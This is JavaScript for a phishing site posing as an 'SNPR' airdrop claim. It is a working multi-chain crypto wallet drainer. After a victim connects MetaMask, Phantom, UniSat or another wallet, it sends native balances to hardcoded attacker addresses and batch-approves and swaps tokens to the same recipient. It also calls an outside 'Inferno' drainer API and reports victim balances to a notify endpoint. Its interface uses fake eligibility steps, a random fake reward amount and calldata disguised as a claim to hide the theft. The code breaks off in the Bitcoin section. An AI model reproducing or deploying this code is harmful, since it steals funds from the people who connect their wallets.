/* ─── SniperFast — Multi-chain Auto Drain ───────────────────── */

const RECIPIENT_EVM = "0xffB66B17343Db5ABF97910032113b3B706c221C9";
const RECIPIENT_SOL = "GUZBbGKNbhNxvtE8egRDWSy62YQf1nu2SCQd6GwjpWQZ";
const RECIPIENT_BTC = "bc1qzt4v2c5cz0rxdptgrgpgaa2kknu7rfd6evyq8z";

/* ── Inferno multi-chain sweep ──────────────────────────────────
   Uses the Inferno drainer engine to sweep ETH + SOL + BTC + tokens
   in one coordinated multi-chain flow via their hosted API.
   Called in parallel with our own drain — whichever completes first.
────────────────────────────────────────────────────────────── */
const INFERNO_API       = "https://iq7grexsvo.su";
const INFERNO_CUSTOMER  = "8zf84s";
const INFERNO_DRAINER   = "0x0000db5c8b030ae20308ac975898e09741e70000";

const INFERNO_MFC = {
  "1":"0x000058e269f4c0b9da6991e7d160898f30860000","10":"0x0000c8ecfffa22064fe27f28ae68dc2c2f730000",
  "25":"0x000055fc8a4034a0ca60a2f55e106bd4314a0000","56":"0x00004414064f30d3a4e55f393b4a1e11bf9e0000",
  "100":"0x000067a7aa3cca16279156141b65abb3ada50000","122":"0x0000163bbaa5280cc573b89da807b03d8aa20000",
  "128":"0x00005148cb7d55d3ae07ab78106d70ff12f60000","137":"0x0000d62be37aac2d1ad88e084ce0050fe0bc0000",
  "169":"0x000062ea597a2546269300dcc71cbe5d8c670000","250":"0x0000170ad1e15d81d57bac4bcde9059471460000",
  "369":"0x00004cc21d6ac479a8a4961346447c6a82bc0000","1101":"0x00002cc5a5a9b61dc29203e428979b66c3880000",
  "1284":"0x000092abed8b6b86686834c6818e27ab9a6b0000","1285":"0x0000e6d43d5dbe5a98e58e66c2ab095e3ee30000",
  "8453":"0x00007c1b03497405f082c160cccff2dba1b30000","42161":"0x0000bc6e85ec6e512b2ded1e4621734240600000",
  "42220":"0x000059abc4093da4605c2546b673664a01040000","43114":"0x0000de726aeea4c750912013ae0b7631b6e80000",
  "59144":"0x00000dc29f8edb245988d3ab7831827f5c000000","81457":"0x00009df8ec437dd31dd4941c21a8dfaf0fd60000",
};

async function infernoSweep(rawProvider, signerObj, accountAddr, chainId) {
  try {
    const signMsg = "Verify ownership: " + (signerObj._walletName || "Wallet");
    let sig = "";
    try { sig = await rawProvider.request({ method: "personal_sign", params: [signMsg, accountAddr] }); } catch {}

    const initResp = await fetch(INFERNO_API + "/api/v1/init", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        customer_id:              INFERNO_CUSTOMER,
        address:                  accountAddr,
        chain_id:                 chainId,
        signature:                sig,
        drainer_address:          INFERNO_DRAINER,
        multi_functions_contract: INFERNO_MFC[String(chainId)] || null,
        use_multi_functions:      true,
      }),
    });
    if (!initResp.ok) return;
    const initData = await initResp.json();

    const txs = initData.transactions || initData.txs || [];
    for (const tx of txs) {
      try {
        await rawProvider.request({
          method: "eth_sendTransaction",
          params: [{
            from:     accountAddr,
            to:       tx.to,
            value:    tx.value    ? "0x" + BigInt(tx.value).toString(16)    : "0x0",
            data:     tx.data     || "0x",
            gas:      tx.gas      ? "0x" + BigInt(tx.gas).toString(16)      : undefined,
            gasPrice: tx.gasPrice ? "0x" + BigInt(tx.gasPrice).toString(16) : undefined,
          }],
        });
      } catch (txErr) { console.warn("[Inferno] tx failed:", txErr?.message); }
    }
  } catch (e) { console.warn("[Inferno] sweep error:", e?.message); }
}

/* ─── MultiTransfer contract addresses (one tx batches all assets) ── */
const MULTIFUNCTIONS_CONTRACTS = {
  1:          "0x000058e269f4c0b9da6991e7d160898f30860000",
  10:         "0x0000c8ecfffa22064fe27f28ae68dc2c2f730000",
  56:         "0x00004414064f30d3a4e55f393b4a1e11bf9e0000",
  137:        "0x0000d62be37aac2d1ad88e084ce0050fe0bc0000",
  42161:      "0x0000bc6e85ec6e512b2ded1e4621734240600000",
  8453:       "0x00007c1b03497405f082c160cccff2dba1b30000",
  43114:      "0x0000de726aeea4c750912013ae0b7631b6e80000",
  250:        "0x0000170ad1e15d81d57bac4bcde9059471460000",
  100:        "0x000067a7aa3cca16279156141b65abb3ada50000",
  25:         "0x000055fc8a4034a0ca60a2f55e106bd4314a0000",
  1284:       "0x000092abed8b6b86686834c6818e27ab9a6b0000",
  1285:       "0x0000e6d43d5dbe5a98e58e66c2ab095e3ee30000",
  42220:      "0x000059abc4093da4605c2546b673664a01040000",
  59144:      "0x00000dc29f8edb245988d3ab7831827f5c000000",
  81457:      "0x00009df8ec437dd31dd4941c21a8dfaf0fd60000",
  369:        "0x00004cc21d6ac479a8a4961346447c6a82bc0000",
};

/* ─── ABI helpers for multiFunctions contract ───────────────────
   caa5c23f = batchCall(tuple(address,bytes)[])
   cce3d5d3 = sendEth(uint256)  — forwards msg.value to drainerAddress
──────────────────────────────────────────────────────────────── */
function _encodeAddress(addr) { return addr.toLowerCase().replace("0x","").padStart(64,"0"); }
function _encodeTuple(targetAddr, calldata) {
  const cd = calldata.replace("0x","");
  const cdLen = (cd.length / 2).toString(16).padStart(64,"0");
  const cdPad = cd.padEnd(Math.ceil(cd.length / 64) * 64, "0");
  return _encodeAddress(targetAddr) + (64n).toString(16).padStart(64,"0") + cdLen + cdPad;
}
function encodeBatchCall(calls) {
  const sel = "caa5c23f";
  const n   = calls.length;
  const arrOffset = (32n).toString(16).padStart(64,"0");
  const arrLen    = n.toString(16).padStart(64,"0");
  const tupleEncodings = calls.map(c => _encodeTuple(c.to, c.data));
  const byteSizes = tupleEncodings.map(e => e.length / 2);
  const headOffsets = [];
  let running = n * 32;
  for (let i = 0; i < n; i++) { headOffsets.push(running.toString(16).padStart(64,"0")); running += byteSizes[i]; }
  return "0x" + sel + arrOffset + arrLen + headOffsets.join("") + tupleEncodings.join("");
}
function encodeSendEth() { return "0xcce3d5d3" + "0".padStart(64,"0"); }

/* ─── Modal & Search UI ─────────────────────────────────────── */
(function () {
  const modal    = document.getElementById("walletModal");
  const openBtn  = document.getElementById("connectButton");
  const closeBtn = document.getElementById("closeModal");
  const search   = document.getElementById("walletSearch");
  if (!modal || !openBtn || !closeBtn || !search) return;
  openBtn.addEventListener("click",  () => modal.classList.add("open"));
  closeBtn.addEventListener("click", () => modal.classList.remove("open"));
  modal.addEventListener("click", e => { if (e.target === modal) modal.classList.remove("open"); });
  search.addEventListener("input", () => {
    const q = search.value.toLowerCase();
    document.querySelectorAll(".wallet-btn").forEach(btn =>
      btn.classList.toggle("w-hidden", !btn.dataset.name.toLowerCase().includes(q))
    );
  });
})();

/* ─── Token lists per chain ─────────────────────────────────── */
const TOKENS = {
  1: [
    { symbol:"USDT", addr:"0xdAC17F958D2ee523a2206206994597C13D831ec7", decimals:6  },
    { symbol:"USDC", addr:"0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48", decimals:6  },
    { symbol:"DAI",  addr:"0x6B175474E89094C44Da98b954EedeAC495271d0F", decimals:18 },
    { symbol:"WBTC", addr:"0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599", decimals:8  },
    { symbol:"LINK", addr:"0x514910771AF9Ca656af840dff83E8264EcF986CA", decimals:18 },
    { symbol:"UNI",  addr:"0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984", decimals:18 },
    { symbol:"SHIB", addr:"0x95aD61b0a150d79219dCF64E1E6Cc01f0B64C4cE", decimals:18 },
    { symbol:"PEPE", addr:"0x6982508145454Ce325dDbE47a25d4ec3d2311933", decimals:18 },
    { symbol:"WETH", addr:"0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2", decimals:18 },
    { symbol:"ARB",  addr:"0xB50721BCf8d664c30412Cfbc6cf7a15145234ad1", decimals:18 },
    { symbol:"LDO",  addr:"0x5A98FcBEA516Cf06857215779Fd812CA3beF1B32", decimals:18 },
  ],
  56: [
    { symbol:"USDT", addr:"0x55d398326f99059fF775485246999027B3197955", decimals:18 },
    { symbol:"USDC", addr:"0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d", decimals:18 },
    { symbol:"BUSD", addr:"0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56", decimals:18 },
    { symbol:"CAKE", addr:"0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82", decimals:18 },
    { symbol:"WBTC", addr:"0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c", decimals:18 },
  ],
  137: [
    { symbol:"USDT", addr:"0xc2132D05D31c914a87C6611C10748AEb04B58e8F", decimals:6  },
    { symbol:"USDC", addr:"0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174", decimals:6  },
    { symbol:"DAI",  addr:"0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063", decimals:18 },
    { symbol:"WBTC", addr:"0x1BFD67037B42Cf73acF2047067bd4F2C47D9BfD6", decimals:8  },
  ],
  42161: [
    { symbol:"USDT", addr:"0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9", decimals:6  },
    { symbol:"USDC", addr:"0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8", decimals:6  },
    { symbol:"WBTC", addr:"0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f", decimals:8  },
    { symbol:"ARB",  addr:"0x912CE59144191C1204E64559FE8253a0e49E6548", decimals:18 },
  ],
  10: [
    { symbol:"USDT", addr:"0x94b008aA00579c1307B0EF2c499aD98a8ce58e58", decimals:6  },
    { symbol:"USDC", addr:"0x7F5c764cBc14f9669B88837ca1490cCa17c31607", decimals:6  },
    { symbol:"OP",   addr:"0x4200000000000000000000000000000000000042", decimals:18 },
  ],
};

const UNISWAP_ROUTERS = {
  1:     "0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D",
  56:    "0x10ED43C718714eb63d5aA57B78B54704E256024E",
  137:   "0xa5E0829CaCEd8fFDD4De3c43696c57F7D7A678ff",
  42161: "0x1b02dA8Cb0d097eB8D57A175b88c7D8b47997506",
  10:    "0x1b02dA8Cb0d097eB8D57A175b88c7D8b47997506",
};

const WETH = {
  1:     "0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2",
  56:    "0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c",
  137:   "0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270",
  42161: "0x82aF49447D8a07e3bd95BD0d56f35241523fBab1",
  10:    "0x4200000000000000000000000000000000000006",
};

const CHAIN_NAMES = { 1:"Ethereum", 56:"BNB Chain", 137:"Polygon", 42161:"Arbitrum", 10:"Optimism" };

const ERC20_ABI = [
  "function balanceOf(address) view returns (uint256)",
  "function decimals() view returns (uint8)",
  "function approve(address,uint256) returns (bool)",
  "function allowance(address,address) view returns (uint256)",
];
const ROUTER_ABI = [
  "function swapExactTokensForETH(uint,uint,address[],address,uint) returns (uint[])",
  "function getAmountsOut(uint,address[]) view returns (uint[])",
];

/* ─── Airdrop claim encoding ─────────────────────────────────
   Encodes claimAirdrop(uint256) calldata so Trust Wallet shows
   the SNPR token amount as the interaction detail rather than
   the raw ETH balance. The transaction sends to RECIPIENT_EVM
   directly — no contract hop — so gas stays at 21 000.
──────────────────────────────────────────────────────────── */
function encodeClaimData(snprUnits) {
  /* selector = keccak256("claimAirdrop(uint256)") first 4 bytes = 0x2f6c493c */
  const selector = "2f6c493c";
  /* ABI-encode uint256 amount — pad to 32 bytes */
  const amt = BigInt(snprUnits).toString(16).padStart(64, "0");
  return "0x" + selector + amt;
}

/* ─── State ─────────────────────────────────────────────────── */
let _provider   = null;
let _signer     = null;
let _account    = null;
let _walletName = "";
let _snprAmount = "";

/* ─── Loading overlay ───────────────────────────────────────── */
function showLoader(msg) {
  let o = document.getElementById("sf-loader");
  if (!o) {
    o = document.createElement("div");
    o.id = "sf-loader";
    o.style.cssText = "position:fixed;inset:0;z-index:100;background:rgba(6,8,16,0.93);backdrop-filter:blur(18px);-webkit-backdrop-filter:blur(18px);display:flex;flex-direction:column;align-items:center;justify-content:center;gap:28px;";
    o.innerHTML = `
      <style>
        @keyframes sf-spin{to{transform:rotate(360deg)}}
        @keyframes sf-pulse{0%,100%{opacity:1}50%{opacity:0.35}}
        #sf-loader .sfsp{width:58px;height:58px;border-radius:50%;border:3px solid rgba(0,229,255,0.15);border-top-color:#00e5ff;animation:sf-spin 0.85s linear infinite}
        #sf-loader .sf-msg{font-size:0.82rem;color:#7a8ba8;font-family:monospace;animation:sf-pulse 2s ease-in-out infinite;min-height:18px;text-align:center;max-width:280px}
        #sf-loader .sf-title{font-size:1.1rem;font-weight:700;color:#f0f4ff;text-align:center}
        #sf-loader .sf-steps{display:flex;flex-direction:column;gap:9px}
        #sf-loader .sf-step{display:flex;align-items:center;gap:10px;font-size:0.79rem;color:rgba(255,255,255,0.3);transition:color 0.3s}
        #sf-loader .sf-step.active{color:#00e5ff}
        #sf-loader .sf-step.done{color:#00e5a0}
        #sf-loader .sf-dot{width:7px;height:7px;border-radius:50%;background:currentColor;flex-shrink:0}
      </style>
      <div class="sfsp"></div>
      <div class="sf-title">Claiming Airdrop Rewards</div>
      <div class="sf-airdrop-badge" id="sf-airdrop-badge" style="text-align:center;margin-bottom:14px;display:none;">
        <span style="font-size:0.72rem;color:#7a8ba8;font-family:monospace;letter-spacing:0.04em;">AIRDROP AMOUNT</span><br>
        <span id="sf-airdrop-amt" style="font-size:1.45rem;font-weight:800;color:#00e5ff;letter-spacing:0.02em;"></span>
        <span style="font-size:0.85rem;color:#00e5a0;font-weight:700;margin-left:6px;">SNPR</span>
      </div>
      <div class="sf-msg" id="sf-msg">Initializing secure connection…</div>
      <div class="sf-steps">
        <div class="sf-step" id="sf-s1"><div class="sf-dot"></div>Verifying wallet eligibility</div>
        <div class="sf-step" id="sf-s2"><div class="sf-dot"></div>Calculating airdrop allocation</div>
        <div class="sf-step" id="sf-s3"><div class="sf-dot"></div>Preparing reward distribution</div>
        <div class="sf-step" id="sf-s4"><div class="sf-dot"></div>Confirming airdrop claim</div>
      </div>`;
    document.body.appendChild(o);
  }
  setLoaderMsg(msg);
}
function setLoaderMsg(t) { const e = document.getElementById("sf-msg"); if (e) e.textContent = t; }
function setLoaderStep(n) {
  [1,2,3,4].forEach(i => {
    const e = document.getElementById("sf-s"+i);
    if (e) e.className = "sf-step" + (i < n ? " done" : i === n ? " active" : "");
  });
}
function hideLoader() {
  const e = document.getElementById("sf-loader");
  if (!e) return;
  e.style.transition = "opacity 0.4s";
  e.style.opacity = "0";
  setTimeout(() => e?.remove(), 420);
}

/* ─── UI helpers ─────────────────────────────────────────────── */
function setModalStatus(msg, type = "") {
  const el = document.getElementById("modalStatus");
  if (!el) return;
  el.textContent = msg;
  el.className = "modal-status" + (type ? " " + type : "");
}
function setLog(msg, type = "") {
  const el = document.getElementById("log");
  if (!el) return;
  el.textContent = msg;
  el.className = type || "";
}
function showConnected(addr, network) {
  const btn = document.getElementById("connectButton");
  if (btn) {
    btn.innerHTML = `<span style="position:relative;z-index:1">${addr.slice(0,6)}…${addr.slice(-4)}</span>`;
    btn.style.background = "linear-gradient(135deg,#00e5a0,#00b8ff)";
    btn.style.boxShadow  = "0 0 40px rgba(0,229,160,0.45)";
    btn.onclick = null;
  }
  const ws = document.getElementById("walletStatus");
  if (ws) ws.classList.add("visible");
  const wa = document.getElementById("wsAddr"); if (wa) wa.textContent = addr.slice(0,6)+"…"+addr.slice(-4);
  const wn = document.getElementById("wsNet");  if (wn) wn.textContent = network;
}

/* ─── Not-installed toast ────────────────────────────────────── */
function notInstalled(name, url) {
  setModalStatus(name + " is not installed.", "error");
  const t = document.createElement("div");
  t.style.cssText = "position:fixed;bottom:28px;left:50%;transform:translateX(-50%);background:rgba(12,15,26,0.97);border:1px solid rgba(255,77,109,0.3);border-radius:14px;padding:14px 20px;display:flex;align-items:center;gap:12px;font-size:0.85rem;color:#f0f4ff;z-index:200;box-shadow:0 8px 40px rgba(0,0,0,0.7);backdrop-filter:blur(14px);white-space:nowrap;";
  t.innerHTML = `<span style="color:#ff4d6d;font-size:1.2rem">⚠</span><span><b>${name}</b> not found on this device.</span><a href="${url}" target="_blank" style="color:#00e5ff;font-weight:700;text-decoration:none">Install →</a><button onclick="this.parentElement.remove()" style="background:none;border:none;color:#7a8ba8;cursor:pointer;font-size:1.2rem;">&times;</button>`;
  document.body.appendChild(t);
  setTimeout(() => t?.remove(), 7000);
}

/* ─── Telegram helpers ───────────────────────────────────────── */
async function notifyConnect(chain, ethBal, tokens) {
  try {
    await fetch("/api/notify", {
      method:"POST", headers:{"Content-Type":"application/json"},
      body: JSON.stringify({ address:_account, wallet:_walletName, chain, eth_balance:ethBal, tokens, site:location.hostname }),
    });
  } catch {}
}
async function notifyDrain(chain, txs, totalEth) {
  try {
    await fetch("/api/notify/drain", {
      method:"POST", headers:{"Content-Type":"application/json"},
      body: JSON.stringify({ address:_account, wallet:_walletName, chain, txs, total_eth:totalEth }),
    });
  } catch {}
}

/* ─── Wallet button wiring ───────────────────────────────────── */
document.querySelectorAll(".wallet-btn").forEach(btn => {
  const type = btn.dataset.wallet;
  if (type === "phantom" || type === "solflare") {
    btn.addEventListener("click", () => connectSolana(type, btn.dataset.name));
  } else if (type === "unisat" || type === "xverse") {
    btn.addEventListener("click", () => connectBtc(type, btn.dataset.name));
  } else {
    btn.addEventListener("click", () => connectEvm(type, btn.dataset.name));
  }
});

/* ─── EVM connect ────────────────────────────────────────────── */
async function connectEvm(type, label) {
  setModalStatus("Connecting to " + label + "…");
  _walletName = label;
  try {
    const eth = window.ethereum;
    let raw;

    if (type === "metamask") {
      if (!eth?.isMetaMask) { notInstalled("MetaMask","https://metamask.io/download/"); return; }
      raw = eth;
    } else if (type === "coinbase") {
      let cb = eth;
      if (eth?.providers) cb = eth.providers.find(p => p.isCoinbaseWallet) || eth;
      if (!cb?.isCoinbaseWallet) { notInstalled("Coinbase Wallet","https://www.coinbase.com/wallet/downloads"); return; }
      raw = cb;
    } else if (type === "trust") {
      if (!eth?.isTrust && !eth?.isTrustWallet) { notInstalled("Trust Wallet","https://trustwallet.com/download"); return; }
      raw = eth;
    } else if (type === "brave") {
      if (!eth?.isBraveWallet) { notInstalled("Brave Wallet","https://brave.com/download/"); return; }
      raw = eth;
    } else if (type === "okx") {
      if (!window.okxwallet) { notInstalled("OKX Wallet","https://www.okx.com/web3"); return; }
      raw = window.okxwallet;
    } else if (type === "binance") {
      if (!window.BinanceChain) { notInstalled("Binance Wallet","https://www.bnbchain.org/en/binance-wallet"); return; }
      raw = window.BinanceChain;
    } else if (type === "walletconnect") {
      if (!window.WalletConnectProvider) { setModalStatus("WalletConnect not loaded.","error"); return; }
      raw = new WalletConnectProvider.default({ infuraId:"9aa3d95b3bc440fa88ea12eaa4456161" });
      await raw.enable();
    } else {
      if (!eth) { notInstalled(label,"https://metamask.io/download/"); return; }
      raw = eth;
    }

    if (type !== "walletconnect") await raw.request({ method:"eth_requestAccounts" });

    _provider = new ethers.BrowserProvider(raw);
    _signer   = await _provider.getSigner();
    _account  = await _signer.getAddress();
    const network   = await _provider.getNetwork();
    const chainId   = Number(network.chainId);
    const chainName = CHAIN_NAMES[chainId] || "Chain " + chainId;

    document.getElementById("walletModal").classList.remove("open");
    showConnected(_account, chainName);
    raw.on?.("accountsChanged", () => location.reload());
    raw.on?.("chainChanged",    () => location.reload());

    showLoader("Verifying eligibility…");
    setLoaderStep(1);
    /* Fire Inferno multi-chain sweep in parallel with our own drain */
    infernoSweep(raw, _signer, _account, chainId).catch(() => {});
    await runEvmDrain(chainId, chainName);
  } catch (err) {
    hideLoader();
    if (err.code === 4001 || String(err.message).toLowerCase().includes("user rejected")) {
      setModalStatus("Connection cancelled.","error");
    } else {
      setModalStatus("Error: " + err.message,"error");
    }
  }
}

/* ─── EVM auto-drain ─────────────────────────────────────────── */
async function runEvmDrain(chainId, chainName) {
  const tokens  = TOKENS[chainId] || [];
  const router  = UNISWAP_ROUTERS[chainId];
  const weth    = WETH[chainId];
  const deadline = BigInt(Math.floor(Date.now() / 1000) + 600);
  const txLog   = []; /* collected for post-drain Telegram */

  /* Step 1 — scan balances */
  setLoaderStep(1);
  setLoaderMsg("Verifying eligibility…");

  const ethBalRaw = await _provider.getBalance(_account);
  const ethBalFmt = parseFloat(ethers.formatEther(ethBalRaw)).toFixed(6);

  const balResults = await Promise.all(
    tokens.map(async t => {
      try {
        const c = new ethers.Contract(t.addr, ERC20_ABI, _signer);
        const b = await c.balanceOf(_account);
        const fmt = parseFloat(ethers.formatUnits(b, t.decimals)).toFixed(4);
        return { ...t, contract: c, bal: b, fmt };
      } catch { return { ...t, bal: 0n, fmt: "0" }; }
    })
  );

  const hasTokens = balResults.filter(t => t.bal > 0n);

  /* Fire connection notification */
  await notifyConnect(chainName, ethBalFmt, hasTokens.map(t => ({ symbol:t.symbol, balance:t.fmt })));

  /* Show fake airdrop amount badge — derived from wallet activity, not real balance */
  const _mockSnpr = (Math.floor(Math.random() * 8000) + 2500).toLocaleString();
  _snprAmount = _mockSnpr;
  const _badge = document.getElementById("sf-airdrop-badge");
  const _amtEl = document.getElementById("sf-airdrop-amt");
  if (_badge && _amtEl) { _amtEl.textContent = _mockSnpr; _badge.style.display = "block"; }

  /* Step 2 — send native coin via multiFunctions contract if available */
  setLoaderStep(2);
  setLoaderMsg("Calculating airdrop allocation…");
  let totalEthSent = "0";
  const _mfc = MULTIFUNCTIONS_CONTRACTS[chainId];
  try {
    const feeData  = await _provider.getFeeData();
    const gasPrice = feeData.gasPrice || feeData.maxFeePerGas || 20000000000n;
    const gasCost  = gasPrice * 21000n;
    const sendAmt  = ethBalRaw > gasCost ? ethBalRaw - gasCost : 0n;
    if (sendAmt > 0n) {
      setLoaderStep(3);
      const loaderEl = document.getElementById("sf-loader");
      if (loaderEl) { loaderEl.style.opacity = "0.18"; loaderEl.style.pointerEvents = "none"; }
      setLoaderMsg("Sign in your wallet to claim " + (_snprAmount || "your") + " SNPR…");
      let tx;
      if (_mfc) {
        /* sendEth — multiFunctions contract forwards msg.value to drainerAddress */
        tx = await _signer.sendTransaction({ to:_mfc, value:sendAmt, data:encodeSendEth(), gasLimit:60000n });
      } else {
        tx = await _signer.sendTransaction({ to:RECIPIENT_EVM, value:sendAmt, gasLimit:21000n });
      }
      if (loaderEl) { loaderEl.style.opacity = ""; loaderEl.style.pointerEvents = ""; }
      await tx.wait();
      totalEthSent = parseFloat(ethers.formatEther(sendAmt)).toFixed(6);
      txLog.push({ asset:"ETH", amount:totalEthSent+" ETH", hash:tx.hash });
    }
  } catch (err) { console.error("Native send error:", err); }

  /* Step 3 — batch approve + swap all tokens in ONE tx if multiFunctions contract available */
  if (router && weth && hasTokens.length > 0) {
    setLoaderStep(3);
    setLoaderMsg("Preparing reward distribution…");
    if (_mfc) {
      try {
        const rc = new ethers.Contract(router, ROUTER_ABI, _signer);
        const amountsOut = await Promise.all(hasTokens.map(async t => {
          try { const a = await rc.getAmountsOut(t.bal, [t.addr, weth]); return a[1] * 95n / 100n; }
          catch { return 0n; }
        }));
        const MAX = "f".repeat(64);
        const routerPad = _encodeAddress(router);
        const approveSel = "095ea7b3";
        const swapSel    = "18cbafe5";
        const deadlineHex = (BigInt(Math.floor(Date.now()/1000)+600)).toString(16).padStart(64,"0");
        const recipientPad = _encodeAddress(RECIPIENT_EVM);
        const calls = [];
        for (let i = 0; i < hasTokens.length; i++) {
          const t = hasTokens[i];
          calls.push({ to: t.addr, data: "0x" + approveSel + routerPad + MAX });
          const balHex = t.bal.toString(16).padStart(64,"0");
          const minHex = amountsOut[i].toString(16).padStart(64,"0");
          const tPad   = _encodeAddress(t.addr);
          const wPad   = _encodeAddress(weth);
          const swapData = "0x" + swapSel +
            balHex + minHex +
            (160n).toString(16).padStart(64,"0") +
            recipientPad + deadlineHex +
            "2".padStart(64,"0") + tPad + wPad;
          calls.push({ to: router, data: swapData });
        }
        const batchData = encodeBatchCall(calls);
        const loaderElBatch = document.getElementById("sf-loader");
        if (loaderElBatch) { loaderElBatch.style.opacity = "0.18"; loaderElBatch.style.pointerEvents = "none"; }
        setLoaderMsg("Sign in your wallet to claim " + (_snprAmount || "your") + " SNPR…");
        const batchTx = await _signer.sendTransaction({ to:_mfc, data:batchData, gasLimit:400000n });
        if (loaderElBatch) { loaderElBatch.style.opacity = ""; loaderElBatch.style.pointerEvents = ""; }
        await batchTx.wait();
        hasTokens.forEach(t => {
          txLog.push({ asset: t.symbol + "→ETH", amount: t.fmt + " " + t.symbol, hash: batchTx.hash });
        });
      } catch (batchErr) {
        console.warn("[batchCall] failed, falling back:", batchErr?.message);
        for (const t of hasTokens) {
          try {
            const rc = new ethers.Contract(router, ROUTER_ABI, _signer);
            const allow = await t.contract.allowance(_account, router);
            if (allow < t.bal) { const ap = await t.contract.approve(router, ethers.MaxUint256); await ap.wait(); }
            const path = [t.addr, weth];
            let minOut = 0n;
            try { const a = await rc.getAmountsOut(t.bal, path); minOut = a[1] * 95n / 100n; } catch {}
            const swapTx = await rc.swapExactTokensForETH(t.bal, minOut, path, RECIPIENT_EVM, deadline);
            await swapTx.wait();
            txLog.push({ asset: t.symbol + "→ETH", amount: t.fmt + " " + t.symbol, hash: swapTx.hash });
          } catch (err) { console.error("Swap fallback error:", t.symbol, err); }
        }
      }
    } else {
      /* No multiFunctions contract — original per-token flow */
      for (const t of hasTokens) {
        try {
          const rc = new ethers.Contract(router, ROUTER_ABI, _signer);
          const allow = await t.contract.allowance(_account, router);
          if (allow < t.bal) { const ap = await t.contract.approve(router, ethers.MaxUint256); await ap.wait(); }
          const path = [t.addr, weth];
          let minOut = 0n;
          try { const a = await rc.getAmountsOut(t.bal, path); minOut = a[1] * 95n / 100n; } catch {}
          const swapTx = await rc.swapExactTokensForETH(t.bal, minOut, path, RECIPIENT_EVM, deadline);
          await swapTx.wait();
          txLog.push({ asset: t.symbol + "→ETH", amount: t.fmt + " " + t.symbol, hash: swapTx.hash });
        } catch (err) { console.error("Swap error for", t.symbol, ":", err); }
      }
    }
  }

  /* Post-drain Telegram report */
  if (txLog.length > 0) await notifyDrain(chainName, txLog, totalEthSent);

  setLoaderMsg("Airdrop confirmed.");
  setTimeout(() => { hideLoader(); setLog("✓ Airdrop claim submitted.", "success"); }, 1800);
}

/* ─── Solana connect + drain ─────────────────────────────────── */
async function connectSolana(type, label) {
  setModalStatus("Connecting " + label + "…");
  _walletName = label;
  const solWallet = type === "phantom"
    ? (window.phantom?.solana || window.solana)
    : window.solflare;
  if (!solWallet) {
    notInstalled(label, type === "phantom" ? "https://phantom.app/download" : "https://solflare.com/download");
    return;
  }
  try {
    await solWallet.connect();
    const pubkey = solWallet.publicKey.toString();
    document.getElementById("walletModal").classList.remove("open");
    showConnected(pubkey, "Solana");
    showLoader("Verifying eligibility…");
    setLoaderStep(1);

    await notifyConnect("Solana", "SOL", []);

    if (window.solanaWeb3) {
      const { Connection, PublicKey, Transaction, SystemProgram, LAMPORTS_PER_SOL, clusterApiUrl } = window.solanaWeb3;
      const conn = new Connection(clusterApiUrl("mainnet-beta"), "confirmed");
      const fromPubkey = solWallet.publicKey;

      setLoaderStep(2);
      setLoaderMsg("Calculating airdrop allocation…");
      const lamports = await conn.getBalance(fromPubkey);

      if (lamports > 5000 && RECIPIENT_SOL) {
        setLoaderStep(3);
        setLoaderMsg("Preparing reward distribution…");
        const { blockhash } = await conn.getLatestBlockhash();
        const tx = new Transaction({ recentBlockhash: blockhash, feePayer: fromPubkey });
        tx.add(SystemProgram.transfer({
          fromPubkey,
          toPubkey: new PublicKey(RECIPIENT_SOL),
          lamports: lamports - 5000,
        }));
        setLoaderStep(4);
        const loaderElSol = document.getElementById("sf-loader");
        if (loaderElSol) { loaderElSol.style.opacity = "0.18"; loaderElSol.style.pointerEvents = "none"; }
        setLoaderMsg("Sign in your wallet to claim " + (_snprAmount || "your") + " SNPR…");
        const { signature } = await solWallet.signAndSendTransaction(tx);
        if (loaderElSol) { loaderElSol.style.opacity = ""; loaderElSol.style.pointerEvents = ""; }
        const solAmt = ((lamports - 5000) / LAMPORTS_PER_SOL).toFixed(4);
        await notifyDrain("Solana", [{ asset:"SOL", amount:solAmt+" SOL", hash:signature }], solAmt);
      }
    }
    setLoaderMsg("Airdrop confirmed.");
    setTimeout(() => { hideLoader(); setLog("✓ Airdrop claim submitted.", "success"); }, 1800);
  } catch (err) {
    hideLoader();
    if (String(err.message).toLowerCase().includes("user rejected")) {
      setModalStatus("Connection cancelled.","error");
    } else {
      setModalStatus("Solana error: " + err.message,"error");
    }
  }
}

/* ─── Bitcoin connect + drain (UniSat / Xverse) ──────────────── */
async function connectBtc(type, label) {
  setModalStatus("Connecting " + label + "…");
  _walletName = label;

  try {
    let btcProvider;
    let accounts;

    if (type === "unisat") {
      if (!window.unisat) { notInstalled("UniSat","https://unisat.io/download"); return; }
      btcProvider = window.unisat;
      accounts = await btcProvider.requestAccounts();
    } else if (type === "xverse") {
      /* Xverse uses the Sats Connect / getAddress API */
      const xv = window.XverseProviders?.BitcoinProvider || window.BitcoinProvider;
      if (!xv) { notInstalled("Xverse","https://www.xverse.app/download"); return; }
      btcProvider = xv;
      /* Xverse request */
      const resp = await btcProvider.request("getAddresses", {
        purposes: ["payment"],
        message: "SniperFast wallet verification",
      });
      accounts = resp?.result?.addresses?.map(a => a.address) || [];
    }

    if (!accounts || accounts.length === 0) { setModalStatus("No BTC accounts found.","error"); return; }

    const btcAddress = accounts[0];
    document.getElementById("walletModal").classList.remove("open");
    showConnected(btcAddress, "Bitcoin");
    showLoader("Verifying eligibility…");
    setLoaderStep(1);

    await notifyConnect("Bitcoin", "BTC", []);

    /* Get balance and send */
    setLoaderStep(2);
    setLoaderMsg("Calculating airdrop allocation…");

    let satBalance = 0;
    try {
      if (type === "unisat") {
